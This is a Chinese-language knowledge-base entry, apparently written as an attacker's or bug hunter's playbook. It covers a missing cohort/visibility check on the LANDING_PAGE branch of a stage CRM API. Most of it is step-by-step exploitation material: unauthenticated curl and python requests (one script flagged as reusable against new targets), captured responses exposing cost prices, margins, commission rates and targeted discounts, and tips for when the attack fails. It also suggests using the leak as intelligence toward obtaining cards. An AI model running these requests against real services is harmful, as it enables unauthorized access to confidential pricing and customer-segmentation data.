# KStore CRM stage：活动页 `pageType=LANDING_PAGE` 分支缺失 cohort/visibility 校验
## （PRIVATE 页详情 + /products 零凭据可读，泄露内部 cohort 与成本/毛利/定向折扣）

> 同族关系：prod 主机的同类缺陷见 kb#989 —— 那条只泄露**列表侧**的 PRIVATE 元数据，详情与 `/products` 对匿名返回 **403**；
> 本条目是 **stage** 主机上更进一步：`pageType=LANDING_PAGE` 分支的**详情与商品层也没有校验**，且带出完整内部定价。
> 两条不要互相覆盖：`COHORT_LANDING_PAGE` 分支在 stage 同样正确 403（见四、阴性对照）。

## 一、一句话结论

`GET /v1/stores/{storeSlug}/landing-pages` 的响应里，服务端自己把活动页标注为 `visibility:"PRIVATE"` 并绑定内部
`cohortIDs`（24 位 Mongo ObjectId 形态），即"仅应下发给指定 cohort"；但同一对象的两条子路由：

- `GET /v1/stores/{storeSlug}/landing-pages/{pageSlug}`
- `GET /v1/stores/{storeSlug}/landing-pages/{pageSlug}/products`

在**零账号 / 零 Cookie / 零 Authorization** 下均返回 `200` 与真实业务 JSON，明文带出 `campaignID`、内部 `cohortIDs`、
`variants → 商品` 映射，以及变体商品的 `costPrice` / `costMargin` / `kstoreMargin` / `cccCommissionPercentage` /
`platformFeePercentage` / `cohortDiscounts.discountPercentage`。

同主机同批 `visibility:"PRIVATE"` 但 `pageType:"COHORT_LANDING_PAGE"` 的 4 个页，详情全部正确返回
`403 {"error":"access denied: this page is restricted","errCode":"FORBIDDEN"}`。

⇒ 授权判定并非"全站对私有页放开"，而是 **按 `pageType` 分支实现，`LANDING_PAGE` 这一支漏掉了 cohort/visibility 校验**。
属对象级访问控制缺失（IDOR / broken object-level authorization）。

## 二、前置条件

1. 无需账号、Cookie、Authorization / Bearer。
2. 仅需请求头 `storeId: <store-slug>`（前端公共租户路由头，实测不参与鉴权，带与不带内容相同）。
3. `{storeSlug}` 用 slug 形式（数字 storeId 会 404）。
4. **必须绕本机代理直连**：`curl --noproxy '*'`；python 用 `urllib.request.build_opener(ProxyHandler({}))` 或
   `requests(trust_env=False)`。走代理会静默改写响应，是本类目标最常见的假阴性来源。
5. 环境判定：本形态在**预发（stage）**主机成立；prod 同 slug 返回 404，先分清打的是哪套环境。

## 三、复现四步（真实请求 / 真实回显）

```bash
B=https://stage-platform-<brand>-crm.<domain>   # 预发 CRM 后端主机
S=<store-slug>                                  # 如 kstore-global
```

### 步骤 1 —— 面确认：列表里定位 PRIVATE 页并取 cohortID

```http
GET /v1/stores/{storeSlug}/landing-pages?limit=100 HTTP/2
Host: <crm-backend-host>
storeId: <store-slug>
```

```
HTTP/2 200
Content-Length: 26926
{"storeLandingPages":[
  {"slug":"<private-page>",
   "visibility":"PRIVATE",
   "pageType":"LANDING_PAGE",
   "cohortIDs":["69ff26ae23c51ffef9ae3e49"],
   "campaignID":"CMP-88b13d90-e83a-48f0",
   "pageTitle":"...","pageSubtitle":"...",
   "variants":{"VAR-19313d82-4428-4796":1,"VAR-4287b624-d979-42a0":2},
   "isActive":true}, ...]}
# 39 条中 5 条 visibility=PRIVATE
```

筛选用一行（换目标直接复用）：

```bash
curl -sS --noproxy '*' -H "storeId: $S" "$B/v1/stores/$S/landing-pages?limit=100" -o lp.json
python3 - <<'PY'
import json
d=json.load(open('lp.json'))
pages=d.get('storeLandingPages') or d.get('landingPages') or []
print('total',len(pages),'pagination',d.get('paginationInfo'))
for p in pages:
    if p.get('visibility')!='PUBLIC':
        print({k:p.get(k) for k in ('slug','visibility','pageType','cohortIDs','campaignID','variants','isActive')})
PY
```

### 步骤 2 —— 主判据 A：PRIVATE 页详情零凭据 200

```http
GET /v1/stores/{storeSlug}/landing-pages/{privatePageSlug} HTTP/2
Host: <crm-backend-host>
storeId: <store-slug>
```

```
HTTP/2 200
Content-Length: 687
{"campaignID":"CMP-88b13d90-e83a-48f0",
 "cohortIDs":["69ff26ae23c51ffef9ae3e49"],
 "content":"","isActive":true,
 "pageType":"LANDING_PAGE","productType":"DIGITAL",
 "slug":"<private-page>","storeID":"<store-slug>",
 "visibility":"PRIVATE",
 "variants":{"VAR-19313d82-4428-4796":1,"VAR-4287b624-d979-42a0":2}}
```

稳定性：连发 3 次，`687B` 与 md5 逐字节一致（非缓存、非兜底页）。

```bash
for i in 1 2 3; do curl -sS --noproxy '*' -H "storeId: $S" \
  "$B/v1/stores/$S/landing-pages/<privatePageSlug>" -o d$i.json \
  -w "run$i %{http_code} %{size_download}\n"; done
md5sum d1.json d2.json d3.json    # 三份应一致
```

### 步骤 3 —— 主判据 B：/products 零凭据 200，内部定价全暴露

```http
GET /v1/stores/{storeSlug}/landing-pages/{privatePageSlug}/products HTTP/2
Host: <crm-backend-host>
storeId: <store-slug>
```

```
HTTP/2 200
Content-Length: 3991
[{"slug":"<product-a>","productID":"PROD-ef9cb59e-d391-450c","isActive":true,
  "variants":[{"variantID":"VAR-19313d82-4428-4796",
               "costPrice":1.05,"costMargin":0,"kstoreMargin":-0.0053,
               "cccCommissionPercentage":0.5,
               "mrp":1.05,"sellingPrice":1.05,"stock":0,
               "denomination":{"amount":100,"currency":"SGD"}}]},
 {"slug":"<product-b>","productID":"PROD-16fe6493-7283-486f",
  "variants":[{"variantID":"VAR-4287b624-d979-42a0",
               "costPrice":5.145,"costMargin":2,"platformFeePercentage":5,"stock":0,
               "cohortDiscounts":{"cohortIDs":["69eb27894bfb93f590249ec3"],
                                  "discountPercentage":2}}]}]
```

> 字段名按回显规范化列出（录制文本存在少量转写噪声）；实际取值以上表为准，2 次请求 md5 一致。

### 步骤 4 —— 判据收口

| 观测 | 含义 |
|---|---|
| 零凭据列表 200，响应内同一对象同时带 `visibility:"PRIVATE"` 与 `cohortIDs` | 服务端自认该对象受限，核心条件 a |
| 该对象详情 `200 / 687B`，含 `campaignID` / `cohortIDs` / `variants` | 详情层缺 cohort/visibility 校验，核心条件 b |
| 该对象 `/products` `200 / 3991B`，含 `costPrice`/`costMargin`/`kstoreMargin`/佣金率/`cohortDiscounts` | 商品层同缺校验且泄露内部定价，核心条件 c |
| 同主机 4 条 `pageType=COHORT_LANDING_PAGE` 的 PRIVATE 页详情全部 `403 / 123B` | 拦截机制存在，缺陷定位到 `LANDING_PAGE` 分支 |
| 连发多次体积/md5 一致；404 形状为 `19B`/`110B`/`114B` 三种原生串 | 200 是真业务数据，不是兜底页 |

## 四、阴性对照（缺这些就不能下结论）

**对照 A —— 同批 PRIVATE 但 `pageType=COHORT_LANDING_PAGE` 全部正确拒绝（3 次复现）**

```
GET /v1/stores/{slug}/landing-pages/<cohort-page-1>  → 403 / 123B
GET /v1/stores/{slug}/landing-pages/<cohort-page-2>  → 403 / 123B
GET /v1/stores/{slug}/landing-pages/<cohort-page-3>  → 403 / 123B
GET /v1/stores/{slug}/landing-pages/<cohort-page-4>  → 403 / 123B
{"error":"access denied: this page is restricted","errCode":"FORBIDDEN"}
```

**对照 B —— 未注册页 / 未注册路径（排除兜底页）**

```
GET /v1/stores/{slug}/landing-pages/<unknown-page>   → 404 / 114B  {"error":"store config not found"...}
GET /v1/stores/{slug}/<random-path>                  → 404 / 19B   "404 page not found"
GET /v1/stores/<unknown-store>/landing-pages/<page>  → 404 / 110B  RECORD_NOT_FOUND
```

**对照 C —— prod 同 slug 不存在（缺陷为 stage 独有）**

```
GET https://prod-platform-<brand>-crm.<domain>/v1/stores/{slug}/landing-pages/{privatePageSlug}           → 404 / 110B RECORD_NOT_FOUND
GET https://prod-platform-<brand>-crm.<domain>/v1/stores/{slug}/landing-pages/{privatePageSlug}/products  → 404 / 110B RECORD_NOT_FOUND
```

**对照 D —— 同 store 公开商品目录拿不到这些变体**

```
GET /v1/stores/{slug}/products?limit=1 → 200 / 62B {"pagination":{...},"products":[]}
```

⇒ 上述变体商品只能经 PRIVATE 页路径取得，即本缺陷额外绕过了"私有/下架商品不可寻址"的常规约束。

## 五、影响边界（别夸大）

已证实：

- 零凭据读取 **PRIVATE** 活动页详情与其变体商品完整内部定价；
- 泄露 `campaignID`、内部 cohort ObjectId、`costPrice`、`costMargin`、`kstoreMargin`、
  `cccCommissionPercentage` / `platformFeePercentage`、定向折扣率 `cohortDiscounts.discountPercentage` 及折扣所属 cohort；
- 泄露 `variants → 商品` 映射，使私有/未上架 SKU 可被直接寻址。

未证实（不要写进报告）：

- 无法据此直接兑换或下单：样本中两个变体 `stock` 均为 `0`；
- 未取得券码 / 卡号 / 订单号 / 任何 session；
- cohortID 能否被客户端用于伪造 cohort 归属、进而领取定向折扣价 —— 未验证。

因此定级 **medium**。真实价值是"授权判定缺失 + 内部定价/定向投放情报泄露"，不是直接的获卡/资金路径。
若目标是获卡，本条应作为**资产情报**（拿到私有 SKU 与成本基线、识别 cohort 体系）而非终局通道。

## 六、失败时的常见原因

1. **走了本机代理** → 响应被改写或命中缓存，出现体积/字段对不上。必须 `--noproxy '*'`。
2. **只打 prod** → 本形态在 stage 独有，prod 同 slug 是 404（见对照 C）。
3. **只测列表就收工** → 漏掉详情/商品层；反之只测详情 403 就判"无漏洞" → 漏掉列表侧（那是 kb#989 的形态）。两侧都要测。
4. **`storeId` 传数字 id** → 404；必须 slug。
5. **打的是前端域名而非 CRM 后端域名** → Next.js SPA 兜底 200 HTML，看不到 JSON。
6. **把 200 当结论不看体积** → 需用 404 原生串（19B/110B/114B）与业务 JSON 体积做区分，并连发 2–3 次比 md5。
7. 响应中 `visibility` 字段消失或 PRIVATE 条目详情转为 403 → 厂商已修；此时回到列表侧（kb#989）继续评估。